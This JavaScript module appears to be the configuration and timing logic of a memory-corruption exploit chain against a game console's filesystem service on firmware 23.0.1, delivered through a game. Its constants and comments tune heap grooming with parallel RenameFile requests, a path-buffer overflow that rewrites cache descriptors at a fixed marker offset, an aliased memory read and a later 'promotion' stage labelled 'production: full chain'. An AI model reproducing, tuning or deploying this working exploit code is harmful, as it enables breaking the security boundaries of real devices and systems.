// Controller Y toggles the detailed wave summaries at runtime. Release builds
// keep this off; manual-payload and relay builds force verbose logging on.
export const VERBOSE_LOGGING = false;

/*
 * Stream the payload's log to `npm run relay` on the PC. The relay is UDP fire-and-forget: if
 * the receiver is absent the payload carries on. `--relay <pc-ip>` on send or persist bakes
 * the address into the payload, so this constant is only the fallback for a hand-built bundle.
 * Empty disables the relay, and the port has to match the receiver's.
 */
export const LOG_RELAY_HOST = "";
export const LOG_RELAY_PORT = 9027;

/*
 * The trigger delay the calibrated build runs with, in nanoseconds. Zero is the settled value:
 * 400 us bought no extra alias, and 2000 us made the guards finish before the trigger, so
 * `no-abort` rejected every arm.
 */
export const DEFAULT_TRIGGER_DELAY_NS = 0;

/*
 * The fixed aim: byte offset of the marker inside every copy payload. A hit needs
 * (marker - d) to be a multiple of the 0x90 descriptor stride within 0x510, so the aim lands
 * exactly on a descriptor head; anything else rewrites a descriptor field, and an aim 0x20
 * past a head writes the block pointer with 0x1400000, so the next read through that entry
 * follows a wild pointer.
 */
export const MARKER_OFFSET = 0x670;

/*
 * The copy-buffer geometry of one wave, from the decrypted 23.0.1 module: the buffer is the
 * 0x301 path-normalizer scratch (class 42: one page per slab, five chunks of 0x330) and the
 * descriptor array is 0x5A0 (class 51: 0x600 per chunk). Both come from the same class
 * allocator, whose page heap hands out a free run from the bottom up, so every class-42 slab
 * the wave holds before the trigger moves the buffer one page up.
 */

/*
 * Diagnostic stop: "alias" ends each attempt right after the cache alias readback, before
 * memory search, address qualification and promotion, then cleans up and lets the retry loop
 * fire the next attempt on the same boot. With one page held per attempt this turns one boot
 * into six independent shots for measuring repeatability. Keep "off" for any production run.
 */
var BENCH_STOP_AFTER = "off";
/*
 * Extra attempts at the same shot when the readback aliased but the address stage that follows
 * did not qualify a plan.
 *
 * An `aliased` readback proves the shot put its buffer at the array's distance. The address
 * copies then run on the same heap through the same pages, so a failure there says discovery
 * missed, not that the shot was wrong. The run gets this many extra attempts at the same shot;
 * the quota is spent once per run, so a boot whose address stage never qualifies cannot loop
 * forever. Zero disarms the extension.
 */
var HIT_REPLAY_ATTEMPTS = 3;
/*
 * Re-sweeps the release search may spend when the first sweep found no candidates at all.
 *
 * The blind case (ALIAS-48) is a hit whose read window holds no live FS structure. A re-sweep
 * opens a fresh neighbourhood and releases it again: one second, no wave. Its yield is expected
 * to be low, because the second batch mostly recycles the first batch's freed blocks; the log
 * line says whether that recycling is real.
 *
 * The gate is the post-sweep alias probe: a run whose alias died skips the re-sweep. Zero
 * disarms it.
 */
var BLIND_RESWEEP_ATTEMPTS = 1;

/**
 * What the dose actually held when the copy started.
 *
 * A guard owns two 0x330 chunks only while its rename handler runs, so the dose is the number
 * of guards still in flight at the trigger's start. `roleTimings` measures each role's send
 * span against the trigger's start: a guard that starts after it never queued its rename, and
 * a guard that ends before it had already freed its chunks. Both under-deliver the aim without
 * failing any other gate, which is how a ten-chunk wave fired a ten-chunk aim with eight.
 */
export function describeDose({roleTimings, guardLabels, chunksPerGuard = 2}) {
    const labels = Array.isArray(guardLabels) ? guardLabels : [];
    const live = [];
    const late = [];
    const gone = [];
    const unknown = [];

    for (const label of labels) {
        const timing = roleTimings ? roleTimings[label] : null;

        if (!timing || !Number.isFinite(timing.relStartUs) || !Number.isFinite(timing.relEndUs)) {
            unknown.push({label, atUs: null});
            continue;
        }

        /*
         * The same boundary the `shape` gate uses: a guard is live when its send started
         * strictly before the trigger and had not returned. Equal ticks count as late, so the
         * log and the gate can never disagree about the same wave.
         */
        if (timing.relStartUs >= 0) {
            late.push({label, atUs: timing.relStartUs});
        } else if (timing.relEndUs <= 0) {
            gone.push({label, atUs: timing.relEndUs});
        } else {
            live.push(label);
        }
    }

    return {
        guardCount: labels.length,
        liveCount: live.length,
        chunks: live.length * chunksPerGuard,
        expectedChunks: labels.length * chunksPerGuard,
        live, late, gone, unknown
    };
}

/** Whether every configured guard was still in flight when the trigger started. */
export function isDoseComplete(dose) {
    const guardCount = Number(dose?.guardCount);

    if (!Number.isSafeInteger(guardCount) || guardCount <= 0) {
        return false;
    }

    return Number(dose.liveCount) >= guardCount;
}

/**
 * Decide what one pin wave does with the cost it measured, and record that decision in `config`.
 *
 * The configured cost is a prior, not a fact: it belongs to the build, and a wave that measures
 * another one has met a different build rather than a bad wave. The first plausible reading
 * becomes a candidate; the next pin wave has to reproduce it exactly, because two independent
 * releases of the same object agreeing is a measurement and one reading can be a spike from
 * another allocation in the same window.
 *
 * Called only for the wave that creates the pin. Returns `{ok, learned, pending, measured,
 * prior, reference}`, where `ok` answers the `pin-cost` gate and `pending` says a first sample
 * was recorded. Mutating `config` is the whole point, so it is not pure; it needs no console,
 * which is why the rule lives here and not in the wave analysis.
 */
export function learnPinCost(config, measured) {
    const prior = config.PINNING_ALLOCATION_BYTES;
    const plausible = Number.isSafeInteger(measured) && measured > 0 &&
        measured <= config.MAX_PLAUSIBLE_PIN_BYTES;
    const result = {ok: measured === prior, learned: false, pending: false,
        measured: measured, prior: prior, reference: prior};

    if (result.ok || !plausible || config.PINNING_COST_LOCKED === true) {
        return result;
    }

    if (config.PINNING_COST_CANDIDATE === measured) {
        config.PINNING_ALLOCATION_BYTES = measured;
        config.PINNING_COST_LOCKED = true;
        result.ok = true;
        result.learned = true;
        result.reference = measured;

        return result;
    }

    config.PINNING_COST_CANDIDATE = measured;
    result.pending = true;

    return result;
}

/**
 * Build the config object a single attempt runs with. Every value below was
 * measured on firmware 23.0.1 with Civ 7 1.0.0, so another build needs its own
 * measurements before these numbers mean anything.
 */
export function createFspIdentityConfig() {
    // ----- Constants and configuration -----

    var SLOT_SIZE = 0x800;
    var WAVE_READ_SIZE = 0x10000;    // 64 KiB IStorage::Read per wave
    /*
     * The 3 MiB dirty write keeps the W0 commit in flight while the canary's 0x5A0 path
     * lookup brackets the pin open (measured: 6/6 hits; 1 MiB shrinks the pin window).
     * A 4 or 7 MiB write did not remove the failures: how long the commit delays the canary
     * depends on the save backend, and a fast boot still lets the canary reply before the
     * pin ends. Larger writes only slow every wave, so the attempt keeps the 3 MiB baseline.
     */
    var DIRTY_FILE_SIZE = 0x300000;  // 3 MiB dirty write (1 MiB measured too small)
    /*
     * The regime gate (PLACE-47): read the buffer-manager level (counter 3) before the attempts;
     * above the target, bounded dirty-write cycles pull it into the band. The band is the
     * corpus's: every production hit reads 0x4000, and no veille-fat boot ever hit above it
     * (ALLOC-84/85). The cycle is one pre-allocated file, one dirty write, one commit, one
     * deferred-return delete -- never held storages, which reach the level and displace the
     * victim instead (PLACE-37). A grown pool can hit above the band, so a cap-exhausted gate
     * still lets the attempts run with the verdict on the log. Zero cycles on a fresh boot.
     */
    /*
     * The gate reads the level before any attempt runs, so its band is the START family, not
     * the before-alias product: the attempt's own carves consume 0x1c000-0x3c000 between the
     * setup baseline and the alias, which brings a fresh boot's before-alias to 0x4000. Winning
     * production starts span 0x4000..0x4c000; veille-fat states that never hit start at 0x58000
     * and up. The canonical pair is start=0x40000 -> before-alias=0x4000. The target keeps the
     * dominant fresh start an exact no-op, pulls a 0x4c000 boot one cycle down into the
     * canonical family, and leaves the veille ~0x6c000 of monotonic cycles (~28 pages each).
     */
    var REGIME_TARGET_C3 = 0x40000;
    /*
     * Cycle cap: a runaway bound, not a budget -- the loop exits on the band, and the verdict
     * line names a cap that never came down.
     */
    var REGIME_DRAIN_MAX_CYCLES = 8;
    /*
     * Dirty file size per cycle: the gate cycles were measured at the 7 MiB scale, so they keep
     * it while the attempt's dirty write runs at 3 MiB, with 5 MiB of headroom under the BC save
     * cap and a commit of its own before the next cycle.
     */
    var REGIME_DRAIN_FILE_BYTES = 0x700000;

    /*
     * Save-space guard: the drain's parked files live on the BC save, and the attempts need
     * more than 0xC00000 (measured temporary save data preparation). 16 MiB leaves 4 MiB of
     * margin above that need. Zero-yield cycles return their file immediately and cost nothing.
     */
    var REGIME_DRAIN_SAVE_GUARD_BYTES = 0x1000000;

    /*
     * Cache-mount parking (STATE-46, remeasured 2026-12-24): the game keeps a writable 'cache'
     * mount with ~27 MiB free. The first 1 MiB create+write+commit transaction parks ~56-60
     * pages in region A and the pages stay held after the tree is deleted, so the pass runs
     * first and frees its files immediately. Sizes above 1 MiB can refuse and poison the mount
     * until reboot; the pass stays at the measured-clean size and stops on the first refusal.
     */
    var REGIME_CACHE_FILE_BYTES = 0x100000;
    var REGIME_CACHE_MAX_CYCLES = 8;
    var REGIME_CACHE_FREE_GUARD_BYTES = 0x800000;
    /*
     * Draw the log panel on the console screen. Kept for runs where the console screen is the
     * only output: the persistence path has no network, so the panel is the whole record. A run
     * captured on the PC with `--save-logs` reads nothing from it and saves one DOM append per
     * line plus the frame pacing.
     */
    var LOG_VISUAL_OVERLAY = true;
    /*
     * One-line run description, printed once at the top of a verbose log. Kept in sync with the
     * armed knobs: a diagnostic run must say so, and a production run must not carry a
     * bench label.
     */
    var RUN_INTENT = "production: full chain, regime gate drains to band, game threads frozen at each attempt, thaw after the neighbor openings";
    /*
     * Waves one cache-address step may spend: the cache-metadata-page, cache-address,
     * cache-period and cache-retained-array stages all call installCacheAddressCopy. The field
     * copy has its own budget, MAX_COPY_WAVES_PER_STEP. Five is one wave above the longest
     * observed step; an address step that fails leaves a dirty endpoint, so the extra wave is
     * kept.
     */
    var MAX_ADDRESS_WAVES_PER_STEP = 5;
    /*
     * Waves one field-copy step may spend. The timing gates accept about two thirds of copy
     * waves; three attempts left a step failing on a full boot often enough to waste an
     * otherwise good alias attempt. Six keeps the same gates and only adds retries, after
     * the observed three-wave aborts (`margin>=300` / `no-abort`).
     */
    var MAX_COPY_WAVES_PER_STEP = 6;
    /*
     * Reservation group builds one copy step may spend before it gives up. A failed build
     * closes its cloned member session and runs before any copy wave, so retrying it costs
     * no wave and keeps the single dirty write already staged for the step. Five attempts
     * spaced by GROUP_RETRY_PAUSE_MS ride out the transient counter noise that fails the
     * strict delta check.
     */
    var MAX_COPY_GROUP_ATTEMPTS = 5;
    /*
     * Pause between two reservation group builds of one step, in milliseconds. The delta
     * check reads a global allocation counter across the 59 creates, so a foreign allocation
     * or free in that ~2 ms window fails it; the observed noise bursts last tens of
     * milliseconds. The pause only runs on the failure path.
     */
    var GROUP_RETRY_PAUSE_MS = 10;
    /*
     * Waves the direct path spends qualifying the pin before the candidate exists.
     * Measured at 2 to 3 per attempt, so five leaves room for one unlucky wave
     * without consuming the whole attempt on pin qualification.
     */
    var MAX_PIN_WAVES = 5;
    /*
     * How many consecutive pin waves may leave the heap counters byte-identical before the pin
     * phase gives up. Two means three waves run: one that sets the reading plus two repeats.
     *
     * A retry is not free: each pin wave writes 3 MiB to the BC save and puts eleven threads in
     * flight. One repeat stays allowed because the counters do not see the window, which is a
     * timing measurement, so an identical vector does not prove an identical outcome.
     */
    var PIN_FROZEN_WAVE_REPEATS = 2;
    var MAX_ADDRESS_CANDIDATES = 5;
    var MAX_POOL_REFINEMENT_READS = 16;
    var MAX_POOL_ANCHOR_CANDIDATES = 4;
    /*
     * Six seeds' worth of external-link checks: the anchor budget is shared across the seed
     * plans of one attempt, and in the 2026-12-26 live failure two fruitless seeds spent 8 each
     * and starved the remaining plans (PROMO-22). A seed that anchors ends at its pool size
     * (7-8 checks in every hit), so the higher cap costs nothing on the nominal path.
     */
    var MAX_METADATA_ANCHOR_CHECKS = 48;
    var MAX_METADATA_PAGE_PROBES = 4;
    var MAX_ROOT_LAYOUT_SCANS = 4;
    var CANARY_LENGTH = 0x5A0;
    var PINNING_ALLOCATION_BYTES = 6960;
    /*
     * The pin's counted cost belongs to the build, not to the heap: it is what the FS reports
     * for one content-storage object. The figure above is a prior, and a wave that measures
     * another one has met a different build. A wave records the first reading as a candidate
     * and adopts it only when a later pin wave reproduces it exactly.
     *
     * `PINNING_COST_LOCKED` says the current figure came from a measurement.
     * `MAX_PLAUSIBLE_PIN_BYTES` keeps a wild reading from teaching anything: a page-backed
     * storage handle is far below a megabyte.
     */
    var PINNING_COST_LOCKED = false;
    var PINNING_COST_CANDIDATE = 0;
    var MAX_PLAUSIBLE_PIN_BYTES = 0x100000;
    var HEAP_JITTER_BYTES = 192;
    /*
     * Read offset for the alias. The cache lookup compares a block-aligned read offset against
     * the entry's key, so the offset has to stay 0x4000-aligned and satisfy
     * (offset >> 14) % 10 === 0; the widened read then returns the block the descriptor already
     * holds, as long as offset + CACHE_READ_SIZE fits the storage.
     */
    var ALIAS_OFFSET = 0x1400000;
    /*
     * How many cache descriptors the alias readback inspects. The content cache holds 10
     * descriptors of 0x90, indexed by (offset >> 14) % 10. The alias offset sits in bucket zero,
     * so ALIAS_OFFSET + slot * CONTROL_SIZE selects descriptor `slot` (T59). The copy's 18-byte
     * prefix rewrites a descriptor's key but keeps the rest, so only a descriptor that already
     * held a block is readable: slots 1 to 9 are primed before the copy, slot 0 keeps the
     * offset-0 block the alias needs.
     *
     * Filling slots 1 to 9 makes the owned cache array look used, so the promotion's array-shape
     * guard accepts that shape next to the empty tail: each written slot reads back as a clean
     * descriptor (clean dirty byte at +0x11, one 0x4000 block at a block-aligned offset). The
     * bootstrap then zeroes the tail, which only leaks those clean blocks.
     *
     * Two primed slots are the smallest count that makes a crossing visible (one 0x90 step):
     * with one slot a copy that crossed the array would still read back as `original`, which
     * would make `STOP_ON_DISPLACED_READBACK` inert.
     */
    var ALIAS_READBACK_SLOTS = 2;
    /*
     * Byte length of every copy payload. 0 keeps the natural length, which grows by one byte
     * per nul-write step. A multiple of SLOT_SIZE holds the transport geometry constant: the
     * same pieces, the same 0x800 descriptors, whatever the marker. Filler after the terminator
     * is inert because the path copy stops at the NUL, and a short marker would otherwise drop
     * pieces and change the heap around the copy position.
     */
    var PAYLOAD_BYTES = 0x1000;
    // The calibrated low floor for both gates, in bytes held in the cache.
    var WINDOW_MINIMUM_CACHE_HELD = 0x600;
    var FIELD_MINIMUM_CACHE_HELD = 0x600;
    /*
     * The FS result code a copy-wave trigger must return. Pin waves return 0x2eea02 (FS
     * description 6005) and copy waves return 0x2eec02 (FS description 6006); a copy wave
     * returning the pin code means the rename hit the wrong path set and the cache write missed
     * the target offset (2/158 original attempts carried one; 0/230 aliased attempts did).
     */
    var EXPECTED_COPY_TRIGGER = 0x2eec02;
    /*
     * Normal alias waves rewrite save:/hole/commit_data (3 MiB) and overlap Commit, which is
     * why the snapshot gets extra re-reads after the release.
     */
    var MONITORING_ROUNDS = 4;
    /*
     * The aliased read window. Upstream narrowed this to 512 KiB from the 2026-12 corpus, but
     * hardware runs with the narrowed window produced repeated blind sweeps (no changed links
     * at all), including a boot that exhausted its whole attempt budget. Restore the 2 MiB
     * window used by the 1.6.x/1.7.0 field builds so release neighbours further out can still
     * be seen; the snapshot scan already compares through Uint32 views, so the extra cost is
     * mostly the four reads per sweep rather than the JS compare.
     */
    var CACHE_READ_SIZE = 0x200000;  // 2 MiB widened read
    /*
     * Window score sampling. The capture is 512 KiB; scoring every 8-byte value would cost a
     * quarter of a million reads, so the score samples the first 256 KiB at 16-byte strides,
     * where the pointer density is highest (1.70% against 0.24% overall). The per-band
     * breakdown in the sweep scores the rest at the coarser stride below.
     */
    var WINDOW_SCORE_BYTES = 0x40000;
    var WINDOW_SCORE_STRIDE = 0x10;
    var WINDOW_BAND_STRIDE = 0x40;
    /*
     * Pre-attempt heap warm-up. Every attempt that ran a sweep (21 of 21 sweep+resweep
     * transitions) starts the next one at ~0x234000 with before-alias around 0x1fc000, while an
     * attempt that never prepared its neighbors leaves the next start below 0x100000 (414 of
     * 415). prepareReleaseNeighbors is the gesture before that state: open content storages, read
     * 16 blocks of 0x4000 in each, close them. Repeating it before the first attempt's baseline
     * costs ~245 ms, writes nothing and leaves no handle behind.
     */
    var WARMUP_NEIGHBORS = 6;
    var WARMUP_PRIME_BLOCKS = 16;
    var CONTROL_SIZE = 0x4000;       // 16 KiB, one cache block
    var ROOT_CAPTURE_SIZE = 0x4D8000;
    var ROOT_CAPTURE_BACK = 0x500000;
    var ROOT_CAPTURE_GAP = 0x28000;
    var ROOT_CAPTURE_CHUNK = 0x28000;
    var ROOT_CAPTURE_CHUNKS = ROOT_CAPTURE_SIZE / ROOT_CAPTURE_CHUNK;
    /*
     * The 18-byte header the copy inserts at MARKER_OFFSET: the entry's logical offset,
     * the range it covers, the data flag, and the NUL that leaves the entry clean. Its
     * shape is fixed: `alias-header.mjs` counts the zero bytes into copy waves and checks
     * that every byte survives path validation.
     */
    var CACHE_ALIAS_PREFIX = [
        0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
        0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
        0x01, 0x00
    ];

    /*
     * Guard dose: the number of RenameFile requests the wave holds in flight before the
     * trigger. A guard sends one request with two 0x300-byte paths; the module allocates a
     * 0x301 class-42 buffer per path before it takes the directory, so a guard holds two 0x330
     * chunks for the length of its handler. Every guard moves the copy buffer by two chunks in
     * the class-42 slab: the free run below the descriptor array is worth 0x1000 per page, and
     * the trigger's buffer lands at (runPages - carvedPages) * 0x1000 - chunkIndex * 0x330
     * below the array.
     *
     * The list is both the guard order and the priority order: workerRoles is built from it,
     * and the last entry signals the trigger after queueing its own send. Only slots 7, 8, 10
     * and 11 carry a rename packet. Four guards is the production dose that puts the trigger
     * at 0x670 on the two-page run.
     *
     * The delays ascend with the list so the first guard in priority order gets the shortest
     * delay and every guard is still in flight when the trigger runs.
     */
    var GUARD_ROLES = [7, 8, 10, 11];
    var guardDelays = [100000, 150000, 200000, 250000];
    /*
     * Path slots: role 2 carries the single path fragment of the 0x1000 payload (two 0x800
     * pieces: the trigger keeps the first, role 2 the second), and every slot that is neither
     * a path role nor a guard stays out of the wave.
     */
    var FRAGMENT_ROLES = [2];
    /*
     * The one class-2 page this attempt holds through its copy phase (the B = 1 shot): held
     * from before the first reservation group and released after the copy, so the attempt
     * leaves the heap as it found it.
     */
    var CLASS_PAGE_BURST_PAGES = 1;
    var roleLabels = ["commit", "bottleneck", "frag0", "frag1", "frag2", "frag3",
        "canary", "filler0", "filler1", "release", "guard0", "guard1", "trigger"];
    /*
     * The worker roles this wave launches, in priority order. The guards are spliced in ahead
     * of the trigger so each one outranks it and queues its rename first, and behind the
     * release slot because they wait on the gate it raises. Adding or removing a role means
     * editing this list or GUARD_ROLES, because the rest of the pipeline reads them. Slot
     * indices stay stable, so roleLabels[i] always names the same role.
     */
    var workerRoles = [0, 1].concat(FRAGMENT_ROLES)
        .concat([6, 9]).concat(GUARD_ROLES).concat([12]);
    var WORKER_COUNT = workerRoles.length;
    /*
     * The mini pin wave runs only the three roles the pin needs: the commit (0), the canary
     * (6) and the release/pin (9). The trigger (12) is what waits on bottleneckDoneGate and
     * guardLaunchedGate, so dropping it is what lets the bottleneck and the guards go. The
     * copy waves keep the full workerRoles.
     */
    var PIN_WORKER_ROLES = [0, 6, 9];

    /*
     * The path roles are the labels of the slots that carry a piece, and the held roles are the
     * canary plus every guard; the overlap set is both together.
     */
    var throughRoles = ["commit"].concat(FRAGMENT_ROLES
        .map(function(role) {
            return roleLabels[role];
        }));
    var heldRoles = ["canary"].concat(GUARD_ROLES.map(function(role) {
        return roleLabels[role];
    })).filter(function(name) {
        return workerRoles.indexOf(roleLabels.indexOf(name)) >= 0;
    });

    /*
     * Held roles are the ones the wave needs alive at the copy: the canary and every guard.
     */
    var overlapRoles = throughRoles.concat(heldRoles);
    var OVERLAP_COUNT = overlapRoles.length;

    /*
     * Every active role except bottleneck (1), release (9) and trigger (12).
     * Those three have separate lifecycle checks; the remaining workers must
     * signal completion before the wave can pass.
     */
    var protectedRoles = workerRoles.filter(function(role) {
        return role !== 1 && role !== 9 && role !== 12;
    });
    return {
        SLOT_SIZE,
        WAVE_READ_SIZE,
        DIRTY_FILE_SIZE,
        LOG_VISUAL_OVERLAY,
        RUN_INTENT,
        MAX_ADDRESS_WAVES_PER_STEP,
        MAX_COPY_WAVES_PER_STEP,
        MAX_COPY_GROUP_ATTEMPTS,
        GROUP_RETRY_PAUSE_MS,
        MAX_PIN_WAVES,
        PIN_FROZEN_WAVE_REPEATS,
        MAX_ADDRESS_CANDIDATES,
        MAX_POOL_REFINEMENT_READS,
        MAX_POOL_ANCHOR_CANDIDATES,
        MAX_METADATA_ANCHOR_CHECKS,
        MAX_METADATA_PAGE_PROBES,
        MAX_ROOT_LAYOUT_SCANS,
        CANARY_LENGTH,
        PINNING_ALLOCATION_BYTES,
        PINNING_COST_LOCKED,
        PINNING_COST_CANDIDATE,
        MAX_PLAUSIBLE_PIN_BYTES,
        HEAP_JITTER_BYTES,
        ALIAS_OFFSET,
        ALIAS_READBACK_SLOTS,
        MARKER_OFFSET,
        PAYLOAD_BYTES,
        BENCH_STOP_AFTER,
        HIT_REPLAY_ATTEMPTS,
        BLIND_RESWEEP_ATTEMPTS,
        CLASS_PAGE_BURST_PAGES,
        REGIME_TARGET_C3,
        REGIME_DRAIN_MAX_CYCLES,
        REGIME_DRAIN_FILE_BYTES,
        REGIME_DRAIN_SAVE_GUARD_BYTES,
        REGIME_CACHE_FILE_BYTES,
        REGIME_CACHE_MAX_CYCLES,
        REGIME_CACHE_FREE_GUARD_BYTES,
        FRAGMENT_ROLES,
        WINDOW_MINIMUM_CACHE_HELD,
        FIELD_MINIMUM_CACHE_HELD,
        EXPECTED_COPY_TRIGGER,
        MONITORING_ROUNDS,
        CACHE_READ_SIZE,
        WINDOW_SCORE_BYTES,
        WINDOW_SCORE_STRIDE,
        WINDOW_BAND_STRIDE,
        WARMUP_NEIGHBORS,
        WARMUP_PRIME_BLOCKS,
        CONTROL_SIZE,
        ROOT_CAPTURE_SIZE,
        ROOT_CAPTURE_BACK,
        ROOT_CAPTURE_GAP,
        ROOT_CAPTURE_CHUNK,
        ROOT_CAPTURE_CHUNKS,
        CACHE_ALIAS_PREFIX,
        GUARD_ROLES,
        guardDelays,
        roleLabels,
        workerRoles,
        WORKER_COUNT,
        PIN_WORKER_ROLES,
        throughRoles,
        heldRoles,
        overlapRoles,
        OVERLAP_COUNT,
        protectedRoles
    };
}
